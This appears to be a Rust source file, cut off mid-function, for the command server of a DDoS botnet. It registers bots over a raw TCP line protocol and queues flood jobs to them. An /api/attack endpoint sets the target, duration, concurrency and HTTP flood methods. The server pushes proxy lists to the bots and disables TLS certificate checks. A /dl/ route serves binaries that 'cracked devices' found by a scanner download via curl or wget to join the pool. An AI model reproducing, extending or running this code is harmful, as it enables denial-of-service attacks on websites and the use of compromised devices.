use std::net::SocketAddr;
use std::collections::VecDeque;
use std::sync::atomic::{AtomicUsize, Ordering};
#[cfg(target_has_atomic = "64")]
use std::sync::atomic::AtomicU64;
// MIPS32 and other 32-bit targets lack hardware 64-bit atomics; fall back to
// a split-word shim exposing the same API surface (new/load/fetch_add/fetch_sub).
#[cfg(not(target_has_atomic = "64"))]
use crate::atomic64::AtomicU64;
use std::sync::{Arc, OnceLock};
use std::time::{Duration, Instant, SystemTime, UNIX_EPOCH};

#[cfg(not(target_has_atomic = "64"))]
mod atomic64 {
    use std::sync::atomic::{AtomicU32, Ordering};

    #[derive(Default)]
    pub struct AtomicU64 {
        lo: AtomicU32,
        hi: AtomicU32,
    }

    impl AtomicU64 {
        pub const fn new(v: u64) -> Self {
            Self {
                hi: AtomicU32::new((v >> 32) as u32),
                lo: AtomicU32::new(v as u32),
            }
        }

        pub fn load(&self, _: Ordering) -> u64 {
            // Re-read hi around lo to catch a torn 64-bit value.
            loop {
                let hi = self.hi.load(Ordering::SeqCst);
                let lo = self.lo.load(Ordering::SeqCst);
                if hi == self.hi.load(Ordering::SeqCst) {
                    return ((hi as u64) << 32) | lo as u64;
                }
            }
        }

        pub fn fetch_add(&self, v: u64, _: Ordering) -> u64 {
            let add_lo = v as u32;
            let add_hi = (v >> 32) as u32;
            let mut old_lo = self.lo.load(Ordering::SeqCst);
            loop {
                let new_lo = old_lo.wrapping_add(add_lo);
                let carry = if new_lo < old_lo { 1 } else { 0 };
                match self.lo.compare_exchange_weak(
                    old_lo,
                    new_lo,
                    Ordering::SeqCst,
                    Ordering::SeqCst,
                ) {
                    Ok(_) => {
                        let prev_hi =
                            self.hi.fetch_add(add_hi.wrapping_add(carry), Ordering::SeqCst);
                        return ((prev_hi as u64) << 32) | old_lo as u64;
                    }
                    Err(x) => old_lo = x,
                }
            }
        }

        pub fn fetch_sub(&self, v: u64, _: Ordering) -> u64 {
            self.fetch_add(v.wrapping_neg(), Ordering::SeqCst)
        }
    }
}

use tokio::io::{AsyncRead, AsyncReadExt, AsyncWrite, AsyncWriteExt};
use tokio::net::{TcpListener, TcpStream};
use tokio::sync::Notify;
use tokio::time::sleep;

use rustls::client::danger::{HandshakeSignatureValid, ServerCertVerified, ServerCertVerifier};
use rustls::pki_types::{CertificateDer, ServerName, UnixTime};
use rustls::{ClientConfig, DigitallySignedStruct, Error as TlsError, SignatureScheme};
use tokio_rustls::TlsConnector;

const API_KEY: &str = match option_env!("LARP_API_KEY") {
    Some(v) => v,
    None => "",
};
const COORDINATOR_PORT: u16 = 3202;

/// Static workers can be supplied as `host:port,host:port` in LARP_WORKERS.
fn static_workers() -> Vec<(String, u16)> {
    std::env::var("LARP_WORKERS")
        .unwrap_or_default()
        .split(',')
        .filter_map(|s| {
            let s = s.trim();
            if s.is_empty() {
                return None;
            }
            let (h, p) = s.rsplit_once(':')?;
            Some((h.to_string(), p.parse().ok()?))
        })
        .collect()
}

// Dynamic worker pool: devices deployed by the scanner register here via
// POST /api/nodes. The coordinator serves arch-specific binaries at /dl/<name>
// so cracked devices can `curl/wget http://<coordinator>:<port>/dl/<name>`.
struct DynWorker {
    host: String,
    port: u16,
    arch: String,
}

static DYN_WORKERS: OnceLock<std::sync::Mutex<Vec<DynWorker>>> = OnceLock::new();

fn dyn_workers() -> &'static std::sync::Mutex<Vec<DynWorker>> {
    DYN_WORKERS.get_or_init(|| std::sync::Mutex::new(Vec::new()))
}

// host:port snapshot = static WORKERS + every registered dynamic worker.
fn worker_list() -> Vec<(String, u16)> {
    let mut v: Vec<(String, u16)> = static_workers();
    if let Ok(m) = dyn_workers().lock() {
        for w in m.iter() {
            v.push((w.host.clone(), w.port));
        }
    }
    v
}
const MAX_JOBS: usize = 32;
const MAX_CONCURRENT: usize = 512;
const SLOT_FACTOR: usize = 16;
const CONN_CAP: usize = 512;
const READ_CAP: usize = 4096;
const BODY_CAP: usize = 65536;

static JOB_SEQ: AtomicU64 = AtomicU64::new(1);
static ACTIVE_JOBS: AtomicUsize = AtomicUsize::new(0);
static ATTACK_REQS: AtomicU64 = AtomicU64::new(0);
static ATTACK_BYTES: AtomicU64 = AtomicU64::new(0);
static ATTACK_ERRORS: AtomicU64 = AtomicU64::new(0);
static LOCAL_JOBS: OnceLock<std::sync::Mutex<std::collections::HashMap<String, tokio::task::AbortHandle>>> =
    OnceLock::new();
static COORD_JOBS: OnceLock<std::sync::Mutex<std::collections::HashMap<String, Vec<(String, String)>>>> =
    OnceLock::new();

fn local_jobs() -> &'static std::sync::Mutex<std::collections::HashMap<String, tokio::task::AbortHandle>> {
    LOCAL_JOBS.get_or_init(|| std::sync::Mutex::new(std::collections::HashMap::new()))
}

fn coord_jobs() -> &'static std::sync::Mutex<std::collections::HashMap<String, Vec<(String, String)>>> {
    COORD_JOBS.get_or_init(|| std::sync::Mutex::new(std::collections::HashMap::new()))
}

// --- TCP raw bot registry (bots connect outbound, same port as HTTP) -------
struct BotEntry {
    id: String,
    geo: String,
    queue: VecDeque<String>,
    notify: Arc<Notify>,
    last_seen: Instant,
}

static BOTS: OnceLock<std::sync::Mutex<std::collections::HashMap<String, BotEntry>>> = OnceLock::new();

fn bots() -> &'static std::sync::Mutex<std::collections::HashMap<String, BotEntry>> {
    BOTS.get_or_init(|| std::sync::Mutex::new(std::collections::HashMap::new()))
}

/// Drop bot entries whose connection died without the handler noticing
/// (killed process / half-open socket). Without this, dead bots keep
/// accumulating queued job lines and inflate the reported bot count.
fn sweep_dead_bots() {
    if let Ok(mut map) = bots().lock() {
        let now = Instant::now();
        map.retain(|_, b| now.duration_since(b.last_seen) < Duration::from_secs(90));
    }
}

fn bots_count() -> usize {
    sweep_dead_bots();
    bots().lock().map(|m| m.len()).unwrap_or(0)
}

/// Push one job line (or STOP line) to every registered bot.
fn bots_enqueue(line: &str) {
    sweep_dead_bots();
    if let Ok(mut map) = bots().lock() {
        for b in map.values_mut() {
            b.queue.push_back(line.to_string());
            b.notify.notify_waiters();
        }
    }
}

/// Push a STOP line to one specific bot (id = bot id).
fn bot_enqueue_stop(bot_id: &str, job_id: &str) {
    let line = format!("STOP {job_id}");
    if let Ok(mut map) = bots().lock() {
        if let Some(b) = map.get_mut(bot_id) {
            b.queue.push_back(line);
            b.notify.notify_waiters();
        }
    }
}

fn stop_local(job_id: &str) -> bool {
    if let Ok(mut map) = local_jobs().lock() {
        if let Some(h) = map.remove(job_id) {
            h.abort();
            return true;
        }
    }
    false
}

struct ActiveGuard;
impl Drop for ActiveGuard {
    fn drop(&mut self) {
        ACTIVE_JOBS.fetch_sub(1, Ordering::SeqCst);
    }
}

async fn stop_workers(children: &[(String, String)]) -> String {
    let mut handles = Vec::with_capacity(children.len());
    for (host, wid) in children.iter().cloned() {
        let host = host.clone();
        let wid = wid.clone();
        if let Some(bot_id) = host.strip_prefix("bot:") {
            // Bot is outbound-only: queue a STOP line for its next POLL.
            bot_enqueue_stop(bot_id, &wid);
            continue;
        }
        handles.push(tokio::spawn(async move {
            let (h, p) = match host.split_once(':') {
                Some((a, b)) => (a.to_string(), b.parse::<u16>().unwrap_or(0)),
                None => (host.clone(), 0),
            };
            let path = format!("/api/stop/{}", wid);
            call_worker(&h, p, &path).await
        }));
    }
    let mut items = String::new();
    for h in handles {
        if let Ok(Ok((code, body))) = h.await {
            if !items.is_empty() {
                items.push(',');
            }
            items.push_str(&format!(r#"{{"code":{},"body":"{}"}}"#, code, json_escape(&body)));
        }
    }
    format!(r#"[{}]"#, items)
}

trait IoStream: AsyncRead + AsyncWrite + Unpin + Send {}
impl<T: AsyncRead + AsyncWrite + Unpin + Send> IoStream for T {}
type Stream = Box<dyn IoStream>;

#[derive(Debug)]
struct NoVerify;

impl ServerCertVerifier for NoVerify {
    fn verify_server_cert(
        &self,
        _end_entity: &CertificateDer<'_>,
        _intermediates: &[CertificateDer<'_>],
        _server_name: &ServerName<'_>,
        _ocsp_response: &[u8],
        _now: UnixTime,
    ) -> Result<ServerCertVerified, TlsError> {
        Ok(ServerCertVerified::assertion())
    }
    fn verify_tls12_signature(
        &self,
        _message: &[u8],
        _cert: &CertificateDer<'_>,
        _dss: &DigitallySignedStruct,
    ) -> Result<HandshakeSignatureValid, TlsError> {
        Ok(HandshakeSignatureValid::assertion())
    }
    fn verify_tls13_signature(
        &self,
        _message: &[u8],
        _cert: &CertificateDer<'_>,
        _dss: &DigitallySignedStruct,
    ) -> Result<HandshakeSignatureValid, TlsError> {
        Ok(HandshakeSignatureValid::assertion())
    }
    fn supported_verify_schemes(&self) -> Vec<SignatureScheme> {
        vec![
            SignatureScheme::RSA_PKCS1_SHA256,
            SignatureScheme::RSA_PKCS1_SHA384,
            SignatureScheme::RSA_PKCS1_SHA512,
            SignatureScheme::ECDSA_NISTP256_SHA256,
            SignatureScheme::ECDSA_NISTP384_SHA384,
            SignatureScheme::ECDSA_NISTP521_SHA512,
            SignatureScheme::RSA_PSS_SHA256,
            SignatureScheme::RSA_PSS_SHA384,
            SignatureScheme::RSA_PSS_SHA512,
            SignatureScheme::ED25519,
        ]
    }
}

struct Rng(u64);

impl Rng {
    fn new(seed: u64) -> Self {
        let s = seed ^ 0x9E37_79B9_7F4A_7C15;
        Rng(if s == 0 { 0x2545_F491_4F6C_DD1D } else { s })
    }
    fn next(&mut self) -> u64 {
        let mut x = self.0;
        x ^= x << 13;
        x ^= x >> 7;
        x ^= x << 17;
        self.0 = x;
        x
    }
    fn below(&mut self, n: usize) -> usize {
        if n == 0 {
            0
        } else {
            (self.next() % n as u64) as usize
        }
    }
}

struct AttackCfg {
    host: String,
    port: u16,
    tls: bool,
    path: String,
    host_header: String,
    server_name: ServerName<'static>,
    connector: Option<TlsConnector>,
    time: u64,
    concurrent: usize,
    rate: f64,
    geo: String,
    ua: String,
    cookie: String,
    referer: String,
    acceptlang: String,
    header: String,
    postdata: String,
    httpmethod: String,
    ver: String,
    chunksize: String,
    maxredirects: usize,
    keepalive: bool,
    uniqueip: bool,
    followredirect: bool,
    retry: bool,
    ignore4xx: bool,
}

#[tokio::main(flavor = "current_thread")]
async fn main() {
    let _ = rustls::crypto::ring::default_provider().install_default();

    let port = listen_port();
    let bind = format!("0.0.0.0:{port}");
    let listener = match TcpListener::bind(&bind).await {
        Ok(l) => l,
        Err(e) => {
            eprintln!("gagal bind {bind}: {e}");
            std::process::exit(1);
        }
    };
    eprintln!("internal api listening on {bind}");
    load_proxy_master_from_disk();

    loop {
        match listener.accept().await {
            Ok((sock, _addr)) => {
                tokio::spawn(async move {
                    let _ = handle_conn(sock).await;
                });
            }
            Err(_) => {
                sleep(Duration::from_millis(10)).await;
            }
        }
    }
}

/// One listener serves both protocols: HTTP API (`GET/POST/...`) and the TCP
/// raw bot protocol (`BOT <secret> <id> [geo]\n...`). The first bytes decide.
async fn handle_conn(mut sock: TcpStream) -> std::io::Result<()> {
    let mut first = vec![0u8; 1024];
    let n = sock.read(&mut first).await?;
    if n == 0 {
        return Ok(());
    }
    first.truncate(n);
    let is_http = starts_with_any(
        &first,
        &[b"GET ", b"POST ", b"HEAD ", b"PUT ", b"DELETE ", b"OPTIONS ", b"PATCH "],
    );
    if is_http {
        handle_http(sock, first).await
    } else if first.len() >= 3 && first[..3].eq_ignore_ascii_case(b"BOT") {
        handle_bot(sock, first).await
    } else {
        // Unknown protocol: answer with a plain error line and close.
        let _ = sock.write_all(b"ERR unknown protocol\n").await;
        let _ = sock.flush().await;
        Ok(())
    }
}

fn starts_with_any(buf: &[u8], prefixes: &[&[u8]]) -> bool {
    prefixes.iter().any(|p| buf.starts_with(p))
}

// --- TCP raw bot protocol ---------------------------------------------------
//
// Line protocol over the same port as HTTP (detected by the leading bytes):
//   bot  -> server : BOT <secret> <bot_id> [geo]
//   server -> bot  : OK <bot_id>            (or ERR unauthorized)
//   bot  -> server : POLL                   (long-poll, held up to 20s)
//   server -> bot  : JOB <json>             (then the bot runs it)
//                    NONE                   (nothing within the wait window)
//                    STOP <job_id>          (stop a previously sent job)
//   bot  -> server : RESULT <job_id> <exit> -> OK
//   bot  -> server : PING                   -> PONG
struct BotConn {
    sock: TcpStream,
    buf: Vec<u8>,
}

impl BotConn {
    async fn read_line(&mut self) -> std::io::Result<Option<String>> {
        loop {
            if let Some(pos) = self.buf.iter().position(|&b| b == b'\n') {
                let mut line: Vec<u8> = self.buf.drain(..=pos).collect();
                if line.last() == Some(&b'\n') {
                    line.pop();
                }
                if line.last() == Some(&b'\r') {
                    line.pop();
                }
                return Ok(Some(String::from_utf8_lossy(&line).into_owned()));
            }
            if self.buf.len() > 65536 {
                return Ok(None);
            }
            let mut tmp = [0u8; 1024];
            let n = self.sock.read(&mut tmp).await?;
            if n == 0 {
                return Ok(None);
            }
            self.buf.extend_from_slice(&tmp[..n]);
        }
    }

    async fn write_line(&mut self, line: &str) -> std::io::Result<()> {
        self.sock.write_all(line.as_bytes()).await?;
        self.sock.write_all(b"\n").await?;
        self.sock.flush().await
    }
}

async fn handle_bot(sock: TcpStream, first: Vec<u8>) -> std::io::Result<()> {
    let mut conn = BotConn { sock, buf: first };
    let first_line = match conn.read_line().await? {
        Some(l) => l,
        None => return Ok(()),
    };
    let mut parts = first_line.split_whitespace();
    let _cmd = parts.next().unwrap_or("");
    let secret = parts.next().unwrap_or("");
    let bot_id = parts.next().unwrap_or("").to_string();
    let geo = parts.next().unwrap_or("").to_string();
    let authed = secret == UPSTREAM_TOKEN || secret == API_KEY;
    if bot_id.is_empty() || !authed {
        let _ = conn.write_line("ERR unauthorized").await;
        return Ok(());
    }

    // Register (or refresh) the bot. A reconnect keeps any queued work.
    let notify = Arc::new(Notify::new());
    {
        if let Ok(mut map) = bots().lock() {
            if let Some(existing) = map.get_mut(&bot_id) {
                existing.geo = geo.clone();
                existing.last_seen = Instant::now();
                existing.notify = notify.clone();
            } else {
                map.insert(
                    bot_id.clone(),
                    BotEntry {
                        id: bot_id.clone(),
                        geo: geo.clone(),
                        queue: VecDeque::new(),
                        notify: notify.clone(),
                        last_seen: Instant::now(),
                    },
                );
            }
        }
    }
    conn.write_line(&format!("OK {bot_id}")).await?;

    // If a master proxy list exists, hand it to the freshly connected bot
    // straight away so it never runs on the stale local proxi.txt.
    if let Some(cur) = proxy_master().lock().ok().and_then(|g| g.clone()) {
        if !cur.is_empty() {
            let line = format!("PROXY {}", b64_encode(cur.as_bytes()));
            let _ = conn.write_line(&line).await;
        }
    }

    loop {
        let line = match conn.read_line().await {
            Ok(Some(l)) => l,
            _ => break,
        };
        let mut it = line.split_whitespace();
        let cmd = it.next().unwrap_or("").to_ascii_uppercase();
        match cmd.as_str() {
            "POLL" => {
                // Take queued work first; otherwise wait up to 20s for a wake.
                let mut next = {
                    if let Ok(mut map) = bots().lock() {
                        if let Some(b) = map.get_mut(&bot_id) {
                            b.last_seen = Instant::now();
                            b.queue.pop_front()
                        } else {
                            break;
                        }
                    } else {
                        None
                    }
                };
                if next.is_none() {
                    let _ = tokio::time::timeout(Duration::from_secs(20), notify.notified()).await;
                    if let Ok(mut map) = bots().lock() {
                        if let Some(b) = map.get_mut(&bot_id) {
                            b.last_seen = Instant::now();
                            next = b.queue.pop_front();
                        } else {
                            break;
                        }
                    }
                }
                match next {
                    Some(item) => {
                        if let Some(rest) = item.strip_prefix("STOP ") {
                            conn.write_line(&format!("STOP {rest}")).await?;
                        } else if item.starts_with("PROXY ") {
                            // Proxy-pool push goes out verbatim (already base64).
                            conn.write_line(&item).await?;
                        } else {
                            conn.write_line(&format!("JOB {item}")).await?;
                        }
                    }
                    None => conn.write_line("NONE").await?,
                }
            }
            "RESULT" => {
                let _ = conn.write_line("OK").await?;
            }
            "PING" => {
                let _ = conn.write_line("PONG").await?;
            }
            "" => {}
            _ => {
                let _ = conn.write_line("ERR unknown").await?;
            }
        }
    }

    if let Ok(mut map) = bots().lock() {
        if let Some(b) = map.get(&bot_id) {
            // Only drop the entry if it still belongs to this connection.
            if Arc::ptr_eq(&b.notify, &notify) {
                map.remove(&bot_id);
            }
        }
    }
    Ok(())
}

async fn handle_http(mut sock: TcpStream, mut buf: Vec<u8>) -> std::io::Result<()> {
    let mut tmp = [0u8; 1024];
    let head_end = loop {
        if let Some(pos) = find_subseq(&buf, b"\r\n\r\n") {
            break pos;
        }
        if buf.len() > 16384 {
            send_json(&mut sock, 431, r#"{"status":"error","message":"header too large"}"#).await?;
            return Ok(());
        }
        let n = sock.read(&mut tmp).await?;
        if n == 0 {
            return Ok(());
        }
        buf.extend_from_slice(&tmp[..n]);
    };

    let head_bytes = buf[..head_end].to_vec();
    let mut body_bytes = buf[head_end + 4..].to_vec();

    let line_end = find_subseq(&head_bytes, b"\r\n").unwrap_or(head_bytes.len());
    let first = String::from_utf8_lossy(&head_bytes[..line_end]).into_owned();
    let mut parts = first.split_whitespace();
    let method = parts.next().unwrap_or("").to_ascii_uppercase();
    let raw_target = parts.next().unwrap_or("").to_string();

    let content_length = header_value(&head_bytes, b"content-length")
        .and_then(|v| std::str::from_utf8(v).ok())
        .and_then(|s| s.trim().parse::<usize>().ok())
        .unwrap_or(0)
        // /api/proxies carries a whole proxy list (hundreds of KB) - allow more.
        .min(if raw_target.starts_with("/api/proxies") {
            8 * 1024 * 1024
        } else {
            65536
        });

    while body_bytes.len() < content_length {
        let n = sock.read(&mut tmp).await?;
        if n == 0 {
            break;
        }
        body_bytes.extend_from_slice(&tmp[..n]);
    }
    if body_bytes.len() > content_length {
        body_bytes.truncate(content_length);
    }

    let header_token = header_value(&head_bytes, b"x-api-token")
        .map(|v| String::from_utf8_lossy(v).trim().to_string())
        .unwrap_or_default();

    let (path, query) = match raw_target.split_once('?') {
        Some((p, q)) => (p.to_string(), q.to_string()),
        None => (raw_target.clone(), String::new()),
    };

    if method == "GET" && (path == "/" || path == "/health") {
        let body = format!(
            r#"{{"status":"ok","active_jobs":{},"role":"{}","requests":{},"bytes":{},"errors":{},"bots":{}}}"#,
            ACTIVE_JOBS.load(Ordering::Relaxed),
            if is_coordinator() { "coordinator" } else { "worker" },
            ATTACK_REQS.load(Ordering::Relaxed),
            ATTACK_BYTES.load(Ordering::Relaxed),
            ATTACK_ERRORS.load(Ordering::Relaxed),
            bots_count()
        );
        send_json(&mut sock, 200, &body).await?;
        return Ok(());
    }

    // Debug: list connected TCP raw bots (same auth as /api/nodes).
    if method == "GET" && path == "/api/bots" {
        let qkey = parse_query(&query)
            .into_iter()
            .find(|(k, _)| k == "key")
            .map(|(_, v)| v)
            .unwrap_or_default();
        let authed_bots = header_token == UPSTREAM_TOKEN || qkey == API_KEY;
        if !authed_bots {
            send_json(&mut sock, 403, r#"{"status":"error","message":"invalid token"}"#).await?;
            return Ok(());
        }
        sweep_dead_bots();
        let mut out = String::from("[");
        if let Ok(map) = bots().lock() {
            let mut first = true;
            for b in map.values() {
                if !first {
                    out.push(',');
                }
                first = false;
                out.push_str(&format!(
                    r#"{{"id":"{}","geo":"{}","queued":{},"idle_ms":{}}}"#,
                    json_escape(&b.id),
                    json_escape(&b.geo),
                    b.queue.len(),
                    b.last_seen.elapsed().as_millis()
                ));
            }
        }
        out.push(']');
        let body = format!(r#"{{"count":{},"bots":{}}}"#, bots_count(), out);
        send_json(&mut sock, 200, &body).await?;
        return Ok(());
    }

    let params = parse_query(&query);
    let val = |k: &str| -> Option<String> {
        params
            .iter()
            .find(|(a, _)| a == k)
            .map(|(_, b)| b.clone())
            .filter(|s| !s.is_empty())
    };

    let query_key = val("key").unwrap_or_default();
    let authed = header_token == UPSTREAM_TOKEN || query_key == API_KEY;

    if (method == "GET" && path == "/api/nodes") || (method == "GET" && path == "/nodes") {
        if !authed {
            send_json(&mut sock, 403, r#"{"status":"error","message":"invalid token"}"#).await?;
            return Ok(());
        }
        send_json(&mut sock, 200, &nodes_payload()).await?;
        return Ok(());
    }
    if (method == "GET" && path == "/api/nodes/info") || (method == "GET" && path == "/nodes/info") {
        send_json(&mut sock, 200, r#"{"nodes":[]}"#).await?;
        return Ok(());
    }
    if (method == "GET" && path == "/api/nodes/history") || (method == "GET" && path == "/nodes/history")
    {
        send_json(&mut sock, 200, r#"{"points":[]}"#).await?;
        return Ok(());
    }
    if method == "GET" && path.starts_with("/api/nodes/") {
        send_json(&mut sock, 200, r#"{"error":"not found"}"#).await?;
        return Ok(());
    }
    if (method == "GET" && path == "/api/geo") || (method == "GET" && path == "/geo") {
        send_json(&mut sock, 200, GEO_PAYLOAD).await?;
        return Ok(());
    }
    if path.starts_with("/api/stop/") {
        if !authed {
            send_json(&mut sock, 403, r#"{"status":"error","message":"invalid token"}"#).await?;
            return Ok(());
        }
        let sid = path.trim_start_matches("/api/stop/").to_string();
        let mut stopped_any = false;
        let mut workers_out = String::from("[]");
        if is_coordinator() {
            let children = coord_jobs()
                .lock()
                .ok()
                .and_then(|mut map| map.remove(&sid));
            if let Some(children) = children {
                let out = stop_workers(&children).await;
                workers_out = out;
                stopped_any = true;
            }
            if sid == "all" {
                let all: Vec<(String, String)> = coord_jobs()
                    .lock()
                    .map(|mut m| m.drain().flat_map(|(_, v)| v).collect())
                    .unwrap_or_default();
                if !all.is_empty() {
                    stop_workers(&all).await;
                }
                stopped_any = true;
            }
        } else {
            stopped_any = stop_local(&sid) || sid == "all";
            if sid == "all" {
                if let Ok(mut map) = local_jobs().lock() {
                    for (_, h) in map.drain() {
                        h.abort();
                    }
                }
            }
            workers_out = format!(r#"[{{"local":{}}}]"#, if stopped_any { "true" } else { "false" });
        }
        let body = format!(
            r#"{{"status":"ok","success":true,"stopped":true,"processed":{},"stopped_any":{},"workers":{}}}"#,
            if stopped_any { "true" } else { "false" },
            if stopped_any { "true" } else { "false" },
            workers_out
        );
        send_json(&mut sock, 200, &body).await?;
        return Ok(());
    }


    if path != "/api/attack" {
        // ---- master proxy pool: POST /api/proxies (replace), GET /api/proxies ----
        if path == "/api/proxies" {
            if !authed {
                send_json(&mut sock, 403, r#"{"status":"error","message":"invalid token"}"#).await?;
                return Ok(());
            }
            if method == "GET" {
                let cur = proxy_master().lock().ok().and_then(|g| g.clone()).unwrap_or_default();
                let n = cur.lines().filter(|l| !l.trim().is_empty()).count();
                let body = format!(r#"{{"status":"ok","count":{}}}"#, n);
                send_json(&mut sock, 200, &body).await?;
                return Ok(());
            }
            if method == "POST" {
                let raw = String::from_utf8_lossy(&body_bytes).into_owned();
                // Accept either {"proxies":"line\nline"} or {"list":"..."} or bare text body.
                let list = json_get(&raw, "proxies")
                    .or_else(|| json_get(&raw, "list"))
                    .unwrap_or(raw);
                let list = list.replace("\\n", "\n").replace("\\r", "");
                let count = list.lines().filter(|l| !l.trim().is_empty()).count();
                if count == 0 {
                    send_json(&mut sock, 400, r#"{"status":"error","message":"no proxies"}"#)
                        .await?;
                    return Ok(());
                }
                push_proxies_to_bots(&list);
                let body = format!(
                    r#"{{"status":"ok","success":true,"count":{},"pushed_to":{}}}"#,
                    count,
                    bots_count()
                );
                send_json(&mut sock, 200, &body).await?;
                return Ok(());
            }
        }
        // ---- worker registration (scanner -> coordinator) ----
        if path == "/api/nodes" && method == "POST" {
            if !authed {
                send_json(&mut sock, 403, r#"{"status":"error","message":"invalid token"}"#).await?;
                return Ok(());
            }
            let body_str = String::from_utf8_lossy(&body_bytes).into_owned();
            let host = json_get(&body_str, "host")
                .or_else(|| json_get(&body_str, "ip"))
                .unwrap_or_default();
            let port: u16 = json_get(&body_str, "port")
                .and_then(|v| v.trim().parse().ok())
                .unwrap_or(0);
            let arch = json_get(&body_str, "arch").unwrap_or_else(|| "unknown".to_string());
            if host.is_empty() || port == 0 {
                send_json(&mut sock, 400, r#"{"status":"error","message":"host+port required"}"#)
                    .await?;
                return Ok(());
            }
            let total = {
                let m = dyn_workers().lock();
                match m {
                    Ok(mut mm) => {
                        if let Some(w) = mm.iter_mut().find(|w| w.host == host && w.port == port) {
                            w.arch = arch.clone();
                        } else {
                            mm.push(DynWorker { host: host.clone(), port, arch: arch.clone() });
                        }
                        mm.len()
                    }
                    Err(_) => 0,
                }
            };
            eprintln!("[+] registered worker {host}:{port} arch={arch} (dynamic pool={total})");
            let body = format!(
                r#"{{"status":"ok","success":true,"host":"{}","port":{},"arch":"{}","dynamic":{}}}"#,
                json_escape(&host),
                port,
                json_escape(&arch),
                total
            );
            send_json(&mut sock, 200, &body).await?;
            return Ok(());
        }
        if path == "/api/nodes" && method == "DELETE" {
            if !authed {
                send_json(&mut sock, 403, r#"{"status":"error","message":"invalid token"}"#).await?;
                return Ok(());
            }
            let body_str = String::from_utf8_lossy(&body_bytes).into_owned();
            let host = json_get(&body_str, "host").unwrap_or_default();
            let port: u16 = json_get(&body_str, "port")
                .and_then(|v| v.trim().parse().ok())
                .unwrap_or(0);
            {
                let m = dyn_workers().lock();
                if let Ok(mut m) = m {
                    m.retain(|w| !(w.host == host && w.port == port));
                }
            }
            send_json(&mut sock, 200, r#"{"status":"ok","success":true}"#).await?;
            return Ok(());
        }
        // ---- arch-specific worker binary distribution ----
        if let Some(name) = path.strip_prefix("/dl/") {
            let name = name.trim_matches('/');
            if is_arch_name(name) {
                // Pterodactyl storage root may be the process CWD, not "/".
                // Try the bare name (relative to CWD) and a few absolute roots.
                let candidates = [
                    name.to_string(),
                    format!("/{}", name),
                    format!("/home/container/{}", name),
                    format!("/mnt/server/{}", name),
                ];
                let mut found: Option<Vec<u8>> = None;
                for c in &candidates {
                    if let Ok(data) = std::fs::read(c) {
                        found = Some(data);
                        break;
                    }
                }
                if let Some(data) = found {
                    let hdr = format!(
                        "HTTP/1.1 200 OK\r\nContent-Type: application/octet-stream\r\nContent-Length: {}\r\nConnection: close\r\n\r\n",
                        data.len()
                    );
                    sock.write_all(hdr.as_bytes()).await?;
                    sock.write_all(&data).await?;
                    sock.flush().await?;
                    return Ok(());
                }
                let cwd = std::env::current_dir()
                    .map(|p| p.display().to_string())
                    .unwrap_or_else(|_| "?".to_string());
                eprintln!("[dl] missing {name}, cwd={cwd}");
                send_json(&mut sock, 404, r#"{"status":"error","message":"arch binary missing"}"#)
                    .await?;
                return Ok(());
            }
            send_json(&mut sock, 404, r#"{"status":"error","message":"unknown arch"}"#).await?;
            return Ok(());
        }
        send_json(&mut sock, 404, r#"{"status":"error","message":"not found"}"#).await?;
        return Ok(());
    }
    if method != "GET" && method != "POST" {
        send_json(&mut sock, 405, r#"{"status":"error","message":"method not allowed"}"#).await?;
        return Ok(());
    }
    if !authed {
        send_json(&mut sock, 403, r#"{"status":"error","message":"invalid key"}"#).await?;
        return Ok(());
    }

    let is_post = method == "POST";
    let body_str = String::from_utf8_lossy(&body_bytes).into_owned();
    let g = |k: &str| -> Option<String> {
        let v = json_get(&body_str, k)?;
        if v.is_empty() {
            None
        } else {
            Some(v)
        }
    };

    let p = |k: &str| -> Option<String> {
        if is_post {
            g(k)
        } else {
            match k {
                "referer" => val("referer").or_else(|| val("ref")),
                _ => val(k),
            }
        }
    };
    let target = match p("target").or_else(|| p("host")) {
        Some(t) => t,
        None => {
            send_json(&mut sock, 400, r#"{"status":"error","message":"target required"}"#)
                .await?;
            return Ok(());
        }
    };
    let time: u64 = p("time")
        .or_else(|| p("duration"))
        .and_then(|v| v.parse().ok())
        .filter(|&v| v > 0 && v <= 86400)
        .unwrap_or(60);
    let raw_method = p("method").unwrap_or_else(|| "hget".to_string()).to_lowercase();
    if !matches!(
        raw_method.as_str(),
        "hget" | "hrax" | "hlegit" | "hfree" | "hfull" | "htor" | "hbrow"
    ) {
        send_json(&mut sock, 400, r#"{"status":"error","message":"unsupported method"}"#)
            .await?;
        return Ok(());
    }
    let concurrent: usize = p("concurrent")
        .and_then(|v| v.parse::<f64>().ok())
        .map(|v| v.max(1.0) as usize)
        .unwrap_or(1)
        .min(MAX_CONCURRENT);
    let rate_in: f64 = p("ratelimit")
        .or_else(|| p("rate"))
        .and_then(|v| v.parse::<f64>().ok())
        .filter(|&v| v.is_finite() && v >= 0.0)
        .unwrap_or(0.0);
    let rate = if rate_in > 0.0 {
        (rate_in * concurrent as f64).min(1_000_000.0)
    } else {
        0.0
    };
    let geo = p("geo").unwrap_or_default();
    let ver = p("ver").unwrap_or_else(|| "2".to_string());
    let ua_mode = p("ua").unwrap_or_default();
    let cookie_mode = p("cookie").unwrap_or_default();
    let ref_mode = p("referer").or_else(|| p("ref")).unwrap_or_default();
    let acceptlang = p("acceptlang").unwrap_or_default();
    let header = p("header").unwrap_or_default();
    let postdata = p("postdata").unwrap_or_default();
    let httpmethod = p("httpmethod").unwrap_or_else(|| "get".to_string());
    let chunksize = p("chunksize").unwrap_or_default();
    let maxredirects: usize = p("maxredirects")
        .and_then(|v| v.parse().ok())
        .unwrap_or(5)
        .min(20);
    let keepalive = !matches!(p("keepalive").as_deref(), Some("false" | "0" | "off"));
    let uniqueip = matches!(p("uniqueip").as_deref(), Some("true" | "1" | "on"));
    let followredirect = !matches!(p("followredirect").as_deref(), Some("false" | "0" | "off"));
    let retry = matches!(p("retry").as_deref(), Some("true" | "1" | "on"));
    let ignore4xx = !matches!(p("ignore4xx").as_deref(), Some("false" | "0" | "off"));

    let cfg = match build_cfg(
        &target,
        time,
        concurrent,
        rate,
        geo.clone(),
        ua_mode.clone(),
        cookie_mode.clone(),
        ref_mode.clone(),
        acceptlang.clone(),
        header.clone(),
        postdata.clone(),
        httpmethod.clone(),
        ver.clone(),
        chunksize.clone(),
        maxredirects,
        keepalive,
        uniqueip,
        followredirect,
        retry,
        ignore4xx,
    ) {
        Ok(c) => Arc::new(c),
        Err(e) => {
            let body = format!(r#"{{"status":"error","message":"{}"}}"#, json_escape(&e));
            send_json(&mut sock, 400, &body).await?;
            return Ok(());
        }
    };

    let fwd_query = format!(
